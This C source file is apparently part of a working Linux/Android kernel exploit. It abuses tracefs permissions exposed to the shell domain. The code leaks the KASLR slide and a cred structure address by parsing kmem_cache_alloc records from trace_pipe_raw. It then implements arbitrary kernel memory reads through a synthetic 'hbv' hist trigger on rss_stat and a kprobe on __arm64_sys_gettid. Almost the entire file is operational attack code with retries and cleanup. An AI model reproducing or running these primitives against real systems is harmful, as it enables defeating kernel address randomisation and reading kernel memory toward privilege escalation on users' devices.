/*
 * tracefs: KASLR slide leak, kmem event setup and the 99163-style kernel read.
 *
 * The device exposes kmem tracepoints to the shell domain: rss_stat/trigger is
 * writable, tracing_on is writable and every per-CPU trace_pipe_raw is
 * readable.  Two independent primitives live here:
 *
 *   leak_slide()  same-value setuid/setgid -> prepare_creds() -> kmem_cache_alloc
 *                 record in trace_pipe_raw -> call_site - link site = slide.
 *                 Verified on 6.1.145 (same path as demo-payloads/99235).
 *   kread64()     synthetic event "hbv" with nine char[] fields + hist on
 *                 rss_stat -> hbv record in /trace -> 9 bytes per fire.
 *                 Handles the 6.1.145 print_synth_event "(efault)" quirk.
 */
#include "histogram.h"

#define RING_KEEP_KB 7

void ring_grow(int kb)
{
    char b[16];

    snprintf(b, sizeof(b), "%d\n", kb);
    if (wr_file(TRACE "/buffer_size_kb", b) != 0)
        wlog("[hist] tracefs: ring not growable, staying at %ld KB\n",
             rd_num(TRACE "/buffer_size_kb"));
}

void ring_restore(void)
{
    char b[16];

    snprintf(b, sizeof(b), "%d\n", RING_KEEP_KB);
    (void)wr_file(TRACE "/buffer_size_kb", b);
}

static void kick_rss_stat(void)
{
    size_t len = 4u << 20;
    unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < len; i += 4096)
        p[i] = 1;
    munmap(p, len);
}

/* A short allocation burst guaranteed to hit kmem_cache_alloc records. */
static void kick_alloc(void)
{
    for (int i = 0; i < 32; i++) {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
    }
}

static int trace_has(const char *needle)
{
    static char buf[1 << 20];
    size_t tot = 0;
    int fd = open(TRACEF, O_RDONLY | O_CLOEXEC);

    if (fd < 0)
        return -1;
    while (tot < sizeof(buf) - 1) {
        ssize_t r = read(fd, buf + tot, sizeof(buf) - 1 - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    if (tot == 0)
        return 0;
    buf[tot] = 0;
    return strstr(buf, needle) != NULL;
}

static int trace_count(const char *needle)
{
    static char buf[1 << 20];
    size_t tot = 0;
    int fd = open(TRACEF, O_RDONLY | O_CLOEXEC);
    int n = 0;
    char *p;

    if (fd < 0)
        return 0;
    while (tot < sizeof(buf) - 1) {
        ssize_t r = read(fd, buf + tot, sizeof(buf) - 1 - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    buf[tot] = 0;
    for (p = buf; (p = strstr(p, needle)) != NULL; p += strlen(needle))
        n++;
    return n;
}

/*
 * Enable kmem:kmem_cache_alloc + kmem:kmalloc (+kfree) through rss_stat
 * triggers, then set rss_stat/enable=1 and force an rss_stat event.  The
 * trigger file reports EINVAL for entries it accepts on this ROM, so
 * readiness is verified by effect (kmem records in the text trace), bounded
 * by wall-clock exactly like wacom-native: only a fresh process recovers a
 * stuck tracefs, so waiting longer inside one process cannot help.
 */
int trace_enable(void)
{
    static const char *const evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:kmalloc\n",
        "enable_event:kmem:kfree\n",
    };

    (void)wr_file(RSS, "!enable_event:kmem:kmem_cache_alloc\n");
    (void)wr_file(RSS, "!enable_event:kmem:kmalloc\n");
    (void)wr_file(RSS, "!enable_event:kmem:kfree\n");
    (void)wr_file(RSS, "!disable_event:kmem:kmem_cache_alloc\n");
    (void)wr_file(RSS, "!disable_event:kmem:kmalloc\n");
    (void)wr_file(RSS, "!disable_event:kmem:kfree\n");
    for (size_t i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        (void)wr_file(RSS, evs[i]);
    (void)wr_file(ENABLE, "1\n");

    {
        long deadline = now_ms() + 500;
        int round = 0;

        while (now_ms() < deadline) {
            round++;
            (void)wr_file(TON, "0");
            (void)wr_file_trunc(TRACEF, "\n");
            (void)wr_file(TON, "1");
            kick_rss_stat();
            kick_alloc();
            usleep(60000);
            (void)wr_file(TON, "0");
            if (trace_has("kmem_cache_alloc:") == 1)
                return 0;
            usleep(140000);
        }
        wlog("[!] tracefs: no kmem records in %d rounds (rss=%d kmem=%d)\n",
             round, trace_count("rss_stat:"), trace_count("kmem_cache_alloc:"));
    }
    return -1;
}

void trace_disable_kmem(void)
{
    static const char *const rm[] = {
        "!enable_event:kmem:kmem_cache_alloc\n",
        "!enable_event:kmem:kmalloc\n",
        "!enable_event:kmem:kfree\n",
        "!disable_event:kmem:kmem_cache_alloc\n",
        "!disable_event:kmem:kmalloc\n",
        "!disable_event:kmem:kfree\n",
    };

    for (size_t i = 0; i < sizeof(rm) / sizeof(rm[0]); i++)
        (void)wr_file(RSS, rm[i]);
    /* The enable_event action leaves the kmem events enabled after the trigger
     * is removed; clear the event switches directly when shell may write them. */
    (void)wr_file(TRACE "/events/kmem/kmem_cache_alloc/enable", "0\n");
    (void)wr_file(TRACE "/events/kmem/kmalloc/enable", "0\n");
    (void)wr_file(TRACE "/events/kmem/kfree/enable", "0\n");
    (void)wr_file(ENABLE, "0\n");
    kick_rss_stat();
}

static void drain_cpu(int cpu)
{
    char path[128];
    unsigned char tmp[65536];
    int fd;
    size_t total = 0;

    snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return;
    while (total < (16u << 20)) {
        ssize_t r = read(fd, tmp, sizeof(tmp));
        if (r <= 0)
            break;
        total += (size_t)r;
    }
    close(fd);
}

void trace_reset(void)
{
    (void)wr_file(TON, "0");
    (void)wr_file_trunc(TRACEF, "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
}

void trace_start(void)
{
    trace_reset();
    (void)wr_file(TON, "1");
}

void trace_stop(void)
{
    (void)wr_file(TON, "0");
}

long trace_read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    int fd;

    snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

/*
 * Walk raw trace ring pages (same layout demo-payloads/99235 verified):
 * page header commit at +8, records from +16, data payload after the 8-byte
 * header when type_len==0 (or 4+type_len*4 bytes otherwise); the event
 * payload starts with trace_entry (pid at +4), then kmem_cache_alloc's
 * call_site +8, ptr +16.
 */
int parse_kmem_leak(const unsigned char *b, size_t n, unsigned int pid,
                    unsigned long long *slide_out, unsigned long long *cred_out)
{
    size_t base;

    for (base = 0; base + 4096 <= n; base += 4096) {
        unsigned long long commit = u64le(b, base + 8);
        size_t o = base + 16;
        size_t end = base + 16 + (size_t)commit;

        if (end > base + 4096)
            end = base + 4096;
        if (end > n)
            end = n;
        while (o + 4 <= end) {
            unsigned int hdr = u32le(b, o);
            unsigned int tl = hdr & 31;
            unsigned int td = hdr >> 5;
            size_t total, p;
            int data = 0;

            if (tl == 29) {
                if (td == 0 || o + 8 > end)
                    break;
                total = 4 + (size_t)u32le(b, o + 4);
                p = o + 4;
            } else if (tl == 30 || tl == 31) {
                total = 8;
                p = o + 4;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)u32le(b, o + 4);
                data = 1;
                p = o + 8;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
                p = o + 4;
            }
            if (total < 4 || o + total > end)
                break;
            if (data && total >= 28 && p + 41 <= end) {
                unsigned int rpid = u32le(b, p + 4);

                if (rpid == pid) {
                    unsigned long long site = u64le(b, p + 8);
                    unsigned long long ptr = u64le(b, p + 16);

                    if ((site & 0x1fffffULL) == (unsigned long long)CRED_SITE_LOW21) {
                        unsigned long long slide = site - CRED_SITE_STATIC;

                        if (slide < KASLR_MAX_SLIDE &&
                            (slide & (KASLR_ALIGN - 1)) == 0 &&
                            is_kernel_ptr(ptr)) {
                            *slide_out = slide;
                            *cred_out = ptr;
                            return 0;
                        }
                    }
                }
            }
            o += total;
        }
    }
    return -1;
}

int leak_slide(unsigned long long *slide_out, unsigned long long *cred_out)
{
    uid_t ruid = 0, euid = 0, suid = 0;
    gid_t rgid = 0, egid = 0, sgid = 0;
    unsigned long long slide = 0, cred = 0;
    const size_t cap = 16u << 20;
    unsigned char *raw;
    int mypid = (int)getpid();
    int found = 0;

    if (getresuid(&ruid, &euid, &suid) != 0 ||
        getresgid(&rgid, &egid, &sgid) != 0) {
        wlog("[!] leak: getresuid/getresgid failed errno=%d\n", errno);
        return -1;
    }
    raw = malloc(cap);
    if (!raw) {
        wlog("[!] leak: out of memory\n");
        return -1;
    }
    for (int mode = 0; mode < 4 && !found; mode++) {
        trace_start();
        switch (mode) {
        case 0: (void)setuid(ruid); break;
        case 1: (void)setgid(rgid); break;
        case 2: (void)setreuid(ruid, euid); break;
        default: (void)setregid(rgid, egid); break;
        }
        trace_stop();
        for (int cpu = 0; cpu < 8 && !found; cpu++) {
            long n = trace_read_cpu(cpu, raw, cap);

            if (n > 0 &&
                parse_kmem_leak(raw, (size_t)n, (unsigned int)mypid,
                                &slide, &cred) == 0) {
                wlog("[+] tracefs: mode=%d cpu=%d bytes=%ld site=%#llx slide=%#llx\n",
                     mode, cpu, n, slide + CRED_SITE_STATIC, slide);
                found = 1;
            }
        }
        if (!found)
            usleep(20000);
    }
    free(raw);
    if (!found) {
        wlog("[!] tracefs: prepare_creds call site not found\n");
        return -1;
    }
    *slide_out = slide;
    if (cred_out)
        *cred_out = cred;
    return 0;
}

/* ------------------------------------------------------------------------
 * 99163-style kernel read: synthetic event hbv + hist on rss_stat.
 * ------------------------------------------------------------------------ */

static void fire_page(void)
{
    volatile unsigned char *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p != MAP_FAILED) {
        p[0] = 1;
        munmap((void *)p, 4096);
    }
}

static void hist_read_init(void)
{
    static int done;

    if (done)
        return;
    /* Keep the ring small for text reads; 7 KB is the boot default and the
     * verified Rust demo ran with it. */
    (void)wr_file(TRACE "/buffer_size_kb", "8\n");
    done = 1;
}

static int synth_def_ok(const char *buf, const char *name, int nfields)
{
    size_t nlen = strlen(name);
    char last[32];
    const char *p = buf;

    snprintf(last, sizeof(last), "char[] s%d", nfields - 1);
    while (*p) {
        const char *eol = strchr(p, '\n');
        size_t len = eol ? (size_t)(eol - p) : strlen(p);

        if (len > nlen + 1 && !strncmp(p, name, nlen) &&
            (p[nlen] == '\t' || p[nlen] == ' ')) {
            char line[1024];
            size_t copy = len < sizeof(line) - 1 ? len : sizeof(line) - 1;

            memcpy(line, p, copy);
            line[copy] = 0;
            if (strstr(line, "char[] s0") && strstr(line, last))
                return 1;
        }
        if (!eol)
            break;
        p = eol + 1;
    }
    return 0;
}

/* Create the synthetic event if it is not already the expected definition.
 * An aborted earlier run can leave hbv busy (delete returns EBUSY); accept it
 * when the stored definition has the required char[] fields. */
static int synth_ensure(const char *name, int nfields)
{
    char def[512], existing[4096], tag[40];
    size_t n = 0;

    snprintf(tag, sizeof(tag), "!%s", name);
    if (rd_file(SYN, existing, sizeof(existing)) == 0 &&
        synth_def_ok(existing, name, nfields))
        return 0;
    (void)wr_file(SYN, tag);
    n += (size_t)snprintf(def + n, sizeof(def) - n, "%s ", name);
    for (int i = 0; i < nfields; i++)
        n += (size_t)snprintf(def + n, sizeof(def) - n, "char[] s%d%s",
                              i, i == nfields - 1 ? "" : " ");
    if (wr_file(SYN, def) == 0)
        return 0;
    if (rd_file(SYN, existing, sizeof(existing)) == 0 &&
        synth_def_ok(existing, name, nfields))
        return 0;
    return -1;
}

/*
 * Parse one hbv record.  6.1.145 prints dynamic string fields as
 *   sN=(efault)<raw byte>sN+1=(efault)<raw byte>...
 * with no separator; standard kernels print "sN=<raw> sN+1=<raw>".  Taking
 * the first byte between s<i>= and the next key handles both.
 */
static int parse_synth_fields(const char *trace, const char *marker,
                              unsigned char *out, int n)
{
    const char *m = NULL, *q, *p;
    int i;
    const int want_pid = (int)getpid();

    /* Use the newest record emitted by THIS task.  The trace text keeps old
     * ring entries until they are overwritten, so a record left by another
     * process must never be mistaken for the current read; the line's
     * TASK-PID field (the digits before " [CPU]") identifies the emitter. */
    for (q = trace; (q = strstr(q, marker)) != NULL; q++) {
        const char *ls = q;
        const char *br, *e, *d;
        int pid = -1;

        while (ls > trace && ls[-1] != '\n')
            ls--;
        br = memchr(ls, '[', (size_t)(q - ls));
        if (br) {
            e = br;
            while (e > ls && e[-1] == ' ')
                e--;
            d = e;
            while (d > ls && d[-1] >= '0' && d[-1] <= '9')
                d--;
            if (d < e) {
                long v = 0;

                for (; d < e; d++)
                    v = v * 10 + (*d - '0');
                pid = (int)v;
            }
        }
        if (pid == want_pid)
            m = q;
    }
    if (!m)
        return -1;
    p = m + strlen(marker);
    for (i = 0; i < n; i++) {
        char key[16], nextkey[20];
        const char *k, *z, *ve;
        size_t klen, nlen;
        int bogus = 0;

        klen = (size_t)snprintf(key, sizeof(key), "s%d=", i);
        k = strstr(p, key);
        if (!k)
            return -1;
        k += klen;
        if (!strncmp(k, "(efault)", 8)) {
            k += 8;
            bogus = 1;
        }
        if (i < n - 1) {
            nlen = (size_t)snprintf(nextkey, sizeof(nextkey), "s%d=", i + 1);
            (void)nlen;
            z = strstr(k, nextkey);
            if (!z)
                return -1;
            ve = z;
            if (!bogus && ve > k && ve[-1] == ' ')
                ve--;
            out[i] = (ve > k) ? (unsigned char)*k : 0;
            p = z;
        } else {
            z = strchr(k, '\n');
            ve = z ? z : k + strlen(k);
            if (!bogus && ve > k && ve[-1] == ' ')
                ve--;
            out[i] = (ve > k) ? (unsigned char)*k : 0;
        }
    }
    return 0;
}

static int read_trace_text(char *buf, size_t cap)
{
    int fd = open(TRACEF, O_RDONLY | O_CLOEXEC);
    size_t tot = 0;

    if (fd < 0)
        return -1;
    while (tot < cap - 1) {
        ssize_t r = read(fd, buf + tot, cap - 1 - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    buf[tot] = 0;
    return tot > 0 ? (int)tot : -1;
}

/* ------------------------------------------------------------------------
 * Fast read paths (ported from the 5.15.197 engine).
 *
 *   kfast  persistent kprobe on __arm64_sys_gettid: one gettid syscall per
 *          8 bytes plus one trace read.  Enabled when tracefs accepts the
 *          kprobe; every caller falls back to the slow 99163 hist reader
 *          when it is unavailable.
 *   pfast  persistent hbv hist trigger for the capture poll: the trigger is
 *          built once per prep and each poll is fire + read /trace_pipe.
 * ------------------------------------------------------------------------ */

#define TRACE_PIPE   TRACE "/trace_pipe"
#define DYN_EVENTS   TRACE "/dynamic_events"
#define KFAST_DIR    TRACE "/events/kprobes/ekread"
#define KFAST_EN     KFAST_DIR "/enable"
#define KFAST_FILTER KFAST_DIR "/filter"
#define KFAST_CMD    "p:kprobes/ekread __arm64_sys_gettid v=+0(+8(%x0)):x64"

static char g_trace_buf[1 << 18];

/* Persistent per-CPU raw trace drain fds: consumed before every read so
 * /trace only contains the record emitted by this fire (the /trace write is
 * a stub on 6.1). */
static int g_drain_fd[8];
static int g_drain_init;

static void kread_drain(void)
{
    unsigned char tmp[65536];

    if (!g_drain_init) {
        for (int c = 0; c < 8; c++)
            g_drain_fd[c] = -1;
        g_drain_init = 1;
    }
    for (int c = 0; c < 8; c++) {
        size_t total = 0;

        if (g_drain_fd[c] < 0) {
            char path[128];

            snprintf(path, sizeof(path),
                     TRACE "/per_cpu/cpu%d/trace_pipe_raw", c);
            g_drain_fd[c] = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
            if (g_drain_fd[c] < 0)
                continue;
        }
        while (total < (16u << 20)) {
            ssize_t r = read(g_drain_fd[c], tmp, sizeof(tmp));

            if (r <= 0)
                break;
            total += (size_t)r;
        }
    }
}

void kread_close_fds(void)
{
    if (!g_drain_init)
        return;
    for (int c = 0; c < 8; c++) {
        if (g_drain_fd[c] >= 0)
            close(g_drain_fd[c]);
        g_drain_fd[c] = -1;
    }
}

/* ---- kfast: persistent kprobe reader ---- */
static int g_kfast; /* 0 = untried, 1 = ready, -1 = unavailable */

int kfast_active(void) { return g_kfast == 1; }

int kfast_try_enable(void)
{
    struct cve_shared *sh = cve_shared();
    char filt[96];
    int tid;

    if (g_kfast == 1)
        return 0;
    if (g_kfast == -1)
        return -1;
    g_kfast = -1;
    hist_read_init();
    tid = (int)syscall(178);
    if (wr_file(DYN_EVENTS, KFAST_CMD) != 0)
        goto fail;
    snprintf(filt, sizeof(filt), "common_pid == %d", tid);
    if (wr_file(KFAST_FILTER, filt) != 0) {
        (void)wr_file(DYN_EVENTS, "-:kprobes/ekread");
        goto fail;
    }
    if (wr_file(KFAST_EN, "1\n") != 0) {
        (void)wr_file(DYN_EVENTS, "-:kprobes/ekread");
        goto fail;
    }
    g_kfast = 1;
    if (sh) {
        sh->kfast_ready = 1;
        sh->kfast_parent_tid = tid;
    }
    wlog("[hist] fast reader: kprobe ekread ready (tid=%d)\n", tid);
    return 0;
fail:
    wlog("[hist] fast reader: kprobe unavailable, staying on slow reader\n");
    return -1;
}

static void kfast_attach_child(void)
{
    struct cve_shared *sh = cve_shared();
    char filt[96];
    int me;

    if (g_kfast != 1)
        return;
    me = (int)syscall(178);
    if (sh && sh->kfast_parent_tid > 0)
        snprintf(filt, sizeof(filt), "common_pid == %d || common_pid == %d",
                 sh->kfast_parent_tid, me);
    else
        snprintf(filt, sizeof(filt), "common_pid == %d", me);
    if (wr_file(KFAST_FILTER, filt) != 0) {
        g_kfast = -1;
        wlog("[!] kfast: cannot extend filter tid=%d; slow reader\n", me);
    }
}

static int kfast_read_raw(unsigned long long addr, unsigned char *out, int len)
{
    int chunks = (len + 7) / 8;
    char *q;
    int n;

    if (g_kfast != 1 || chunks <= 0 || chunks > 32)
        return -1;
    kread_drain();
    (void)wr_file(TON, "1\n");
    for (int i = 0; i < chunks; i++)
        (void)syscall(178, 0, addr + (unsigned long long)i * 8);
    (void)wr_file(TON, "0\n");
    n = read_trace_text(g_trace_buf, sizeof(g_trace_buf));
    if (n <= 0)
        return -1;
    q = g_trace_buf;
    for (int i = 0; i < chunks; i++) {
        char *p = strstr(q, "v=0x");
        unsigned long v;
        int j;

        if (!p)
            return -1;
        v = strtoul(p + 4, NULL, 16);
        for (j = 0; j < 8; j++) {
            int o = i * 8 + j;

            if (o < len)
                out[o] = (unsigned char)(v >> (8 * j));
        }
        q = p + 4;
    }
    return 0;
}

int kread_many64(const unsigned long long *addrs, unsigned long long *out, int n)
{
    char *q;
    int cnt;

    if (g_kfast != 1 || n <= 0 || n > 32)
        return -1;
    kread_drain();
    (void)wr_file(TON, "1\n");
    for (int i = 0; i < n; i++)
        (void)syscall(178, 0, addrs[i]);
    (void)wr_file(TON, "0\n");
    cnt = read_trace_text(g_trace_buf, sizeof(g_trace_buf));
    if (cnt <= 0)
        return -1;
    q = g_trace_buf;
    for (int i = 0; i < n; i++) {
        char *p = strstr(q, "v=0x");

        if (!p)
            return -1;
        out[i] = strtoull(p + 4, NULL, 16);
        q = p + 4;
    }
    return 0;
}

/* ---- slow 99163 hist reader ---- */
static int g_hbv_ready;

static int hbv_ensure(void)
{
    if (g_hbv_ready)
        return 0;
    if (synth_ensure(KR_SYNTH, KR_FIELDS) != 0)
        return -1;
    g_hbv_ready = 1;
    return 0;
}

void kread_prepare(void)
{
    hist_read_init();
    (void)hbv_ensure();
}

static void build_kr_hist(char *hist, size_t cap, unsigned long long addr)
{
    size_t n = (size_t)snprintf(hist, cap, "hist:keys=common_pid");

    for (int i = 0; i < KR_FIELDS; i++)
        n += (size_t)snprintf(hist + n, cap - n, ":p%d=0x%llx",
                              i, addr + (unsigned long long)i);
    (void)snprintf(hist + n, cap - n,
                   ":onmatch(kmem.rss_stat).%s($p0,$p1,$p2,$p3,$p4,$p5,$p6,$p7,$p8)"
                   " if common_pid == %d", KR_SYNTH, (int)getpid());
}

/* ---- pfast: persistent hist poller for pay+HTD_FILE ---- */
static int g_pf_ok;
static int g_pf_fd = -1;
static int g_pf_len;
static char g_pf_rm[800];
static unsigned char g_pf_trace[1 << 16];

int pfast_setup(unsigned long long addr)
{
    char hist[768];
    int fd;

    hist_read_init();
    if (hbv_ensure() != 0)
        return -1;
    fd = open(TRACE_PIPE, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return -1;
    /* Consume any records already sitting in the ring (e.g. the prep reads)
     * so the first poll can only parse records emitted after pfast_setup. */
    for (;;) {
        ssize_t n = read(fd, g_pf_trace, sizeof(g_pf_trace));

        if (n <= 0)
            break;
    }
    build_kr_hist(hist, sizeof(hist), addr);
    /* Same trigger order/state as the slow reader; enable_event and
     * disable_event writes report EINVAL for entries this ROM accepts, so
     * only the hist write result matters. */
    (void)wr_file(RSS, "enable_event:synthetic:hbv");
    if (wr_file(RSS, hist) != 0) {
        (void)wr_file(RSS, "!enable_event:synthetic:hbv");
        (void)wr_file(RSS, "!disable_event:synthetic:hbv");
        close(fd);
        return -1;
    }
    snprintf(g_pf_rm, sizeof(g_pf_rm), "!%s", hist);
    g_pf_fd = fd;
    g_pf_len = 0;
    g_pf_ok = 1;
    return 0;
}

void pfast_cleanup(void)
{
    if (g_pf_fd >= 0) {
        close(g_pf_fd);
        g_pf_fd = -1;
    }
    g_pf_len = 0;
    if (!g_pf_ok)
        return;
    g_pf_ok = 0;
    (void)wr_file(RSS, "!enable_event:synthetic:hbv");
    (void)wr_file(RSS, g_pf_rm);
    (void)wr_file(RSS, "!disable_event:synthetic:hbv");
}

int pfast_read64(unsigned long long *out)
{
    unsigned char b[KR_FIELDS];
    char *nl;
    int consumed;
    int pr;

    if (!g_pf_ok || g_pf_fd < 0)
        return -1;
    (void)wr_file(ENABLE, "1\n");
    (void)wr_file(TON, "1\n");
    fire_page();
    (void)wr_file(ENABLE, "0\n");
    (void)wr_file(TON, "0\n");
    for (;;) {
        ssize_t n;

        if (g_pf_len >= (int)sizeof(g_pf_trace) - 1)
            break;
        n = read(g_pf_fd, g_pf_trace + g_pf_len,
                 sizeof(g_pf_trace) - 1 - (size_t)g_pf_len);
        if (n <= 0)
            break;
        g_pf_len += (int)n;
    }
    if (g_pf_len <= 0)
        return -1;
    nl = memrchr((char *)g_pf_trace, '\n', (size_t)g_pf_len);
    if (!nl)
        return -1;
    consumed = (int)(nl - (char *)g_pf_trace) + 1;
    {
        unsigned char saved = g_pf_trace[consumed];

        g_pf_trace[consumed] = 0;
        memset(b, 0, sizeof(b));
        pr = parse_synth_fields((char *)g_pf_trace, "hbv: ", b, KR_FIELDS);
        g_pf_trace[consumed] = saved;
    }
    g_pf_len -= consumed;
    if (g_pf_len > 0)
        memmove(g_pf_trace, g_pf_trace + consumed, (size_t)g_pf_len);
    if (pr != 0)
        return -1;
    {
        unsigned long long v = 0;

        for (int i = 0; i < 8; i++)
            v |= (unsigned long long)b[i] << (8 * i);
        *out = v;
    }
    return 0;
}

void kread_after_fork(void)
{
    g_drain_init = 1;
    for (int c = 0; c < 8; c++)
        g_drain_fd[c] = -1;
    g_pf_fd = -1;
    g_pf_len = 0;
    g_pf_ok = 0;
    kfast_attach_child();
}

void kread_cleanup(void)
{
    pfast_cleanup();
    kread_close_fds();
    if (g_kfast == 1) {
        (void)wr_file(KFAST_EN, "0");
        (void)wr_file(DYN_EVENTS, "-:kprobes/ekread");
        g_kfast = -1;
    }
}

int kread_batch(unsigned long long addr, unsigned char out[KR_FIELDS])
{
    char hist[768], del[800];
    int got = -1;

    if (kfast_active() && kfast_read_raw(addr, out, KR_FIELDS) == 0)
        return 0;
    hist_read_init();
    if (hbv_ensure() != 0) {
        wlog("[!] kread: cannot create synthetic %s errno=%d\n", KR_SYNTH, errno);
        return -1;
    }
    build_kr_hist(hist, sizeof(hist), addr);

    /* The rss_stat trigger file reports EINVAL for entries it accepts; only
     * the hist write result matters. */
    (void)wr_file(RSS, "enable_event:synthetic:hbv");
    if (wr_file(RSS, hist) == 0) {
        kread_drain();
        (void)wr_file(ENABLE, "1\n");
        (void)wr_file(TON, "1\n");
        fire_page();
        (void)wr_file(ENABLE, "0\n");
        (void)wr_file(TON, "0\n");
        if (read_trace_text(g_trace_buf, sizeof(g_trace_buf)) > 0) {
            if (parse_synth_fields(g_trace_buf, "hbv: ", out, KR_FIELDS) == 0)
                got = 0;
        }
    }

    snprintf(del, sizeof(del), "!%s", hist);
    (void)wr_file(RSS, "!enable_event:synthetic:hbv");
    (void)wr_file(RSS, del);
    (void)wr_file(RSS, "!disable_event:synthetic:hbv");
    return got;
}

int kread64(unsigned long long addr, unsigned long long *out)
{
    unsigned char b[KR_FIELDS];

    for (int t = 0; t < 4; t++) {
        if (kread_batch(addr, b) == 0) {
            unsigned long long v = 0;

            for (int i = 0; i < 8; i++)
                v |= (unsigned long long)b[i] << (8 * i);
            *out = v;
            return 0;
        }
        usleep(20000);
    }
    return -1;
}

int kread_bytes(unsigned long long addr, unsigned char *out, int len)
{
    int off = 0;

    while (off < len) {
        unsigned char b[KR_FIELDS];
        int chunk = len - off > KR_FIELDS ? KR_FIELDS : len - off;

        if (kread_batch(addr + (unsigned long long)off, b) != 0)
            return -1;
        memcpy(out + off, b, (size_t)chunk);
        off += chunk;
    }
    return 0;
}

int kread_str(unsigned long long addr, char *out, int len)
{
    unsigned char b[KR_FIELDS];
    int i;

    for (int t = 0; t < 4; t++) {
        if (kread_batch(addr, b) == 0) {
            for (i = 0; i < KR_FIELDS && i < len - 1; i++)
                out[i] = (char)b[i];
            out[i] = 0;
            return 0;
        }
        usleep(20000);
    }
    return -1;
}

/* A killed run can leave the unnamed read histogram behind, which makes every
 * later kread fail; re-issue its own normalised command with '!' to drop it. */
void clean_hbv_hist(void)
{
    static char tb[8192], cmd[8500];
    char *line, *end;

    if (rd_file(RSS, tb, sizeof(tb)) > 0) {
        line = strstr(tb, "hist:keys=common_pid");
        if (line) {
            end = strchr(line, '\n');
            if (end)
                *end = 0;
            end = strstr(line, " [active]");
            if (end)
                *end = 0;
            snprintf(cmd, sizeof(cmd), "!%s", line);
            (void)wr_file(RSS, "!enable_event:synthetic:hbv");
            (void)wr_file(RSS, "!disable_event:synthetic:hbv");
            (void)wr_file(RSS, cmd);
        }
    }
    (void)wr_file(RSS, "!enable_event:synthetic:hbv");
    (void)wr_file(RSS, "!disable_event:synthetic:hbv");
    (void)wr_file(SYN, "!hbv");
}
